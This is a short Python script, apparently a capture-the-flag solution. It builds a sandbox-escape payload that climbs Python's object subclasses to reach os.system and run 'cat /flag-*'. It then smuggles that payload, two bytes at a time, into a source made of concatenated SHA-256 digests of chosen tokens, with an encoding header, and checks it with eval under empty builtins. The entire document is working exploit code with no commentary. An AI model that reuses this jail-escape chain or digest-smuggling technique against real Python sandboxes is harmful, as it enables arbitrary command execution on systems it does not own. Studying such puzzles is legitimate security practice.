from hashlib import sha256
ORIG="().__class__.__base__.__subclasses__()[159].__init__.__globals__['system']('cat /flag-*')"
PAY='('+ORIG+'),'
assert len(PAY)%2==0
m={}
for line in open('seed64.out'):
 k,pos,aux,tok=line.split()
 if k!='3':continue
 d=sha256(repr(tok).encode()).digest();p=int(pos)
 assert d[p] in b'\r\n' and d[p+3]==35
 pair=d[p+1:p+3]
 m.setdefault(pair,[]).append(tok)
missing=[]; toks=[]
for i in range(0,len(PAY),2):
 pair=PAY[i:i+2].encode(); arr=m.get(pair,[])
 print(i,repr(PAY[i:i+2]),len(arr),arr[0] if arr else 'MISSING')
 if not arr:missing.append(pair)
 else:toks.append(arr[0])
print('missing',missing)
header=['x00004f4a47','x00931f420f','x2877dad721']
alltokens=header+toks
open('input.txt','w').write(' '.join(alltokens)+'\n')
source=b''.join(sha256(repr(t).encode()).digest() for t in alltokens)
open('source.bin','wb').write(source)
print('tokens',len(alltokens),'source',len(source),'encoding header repr',repr(source[:96]))
print('source decoded:\n',source.decode('iso8859-4'))
try:
 r=eval(source,{'__builtins__':{}});print('eval result',r)
except Exception as e:
 import traceback;traceback.print_exc()
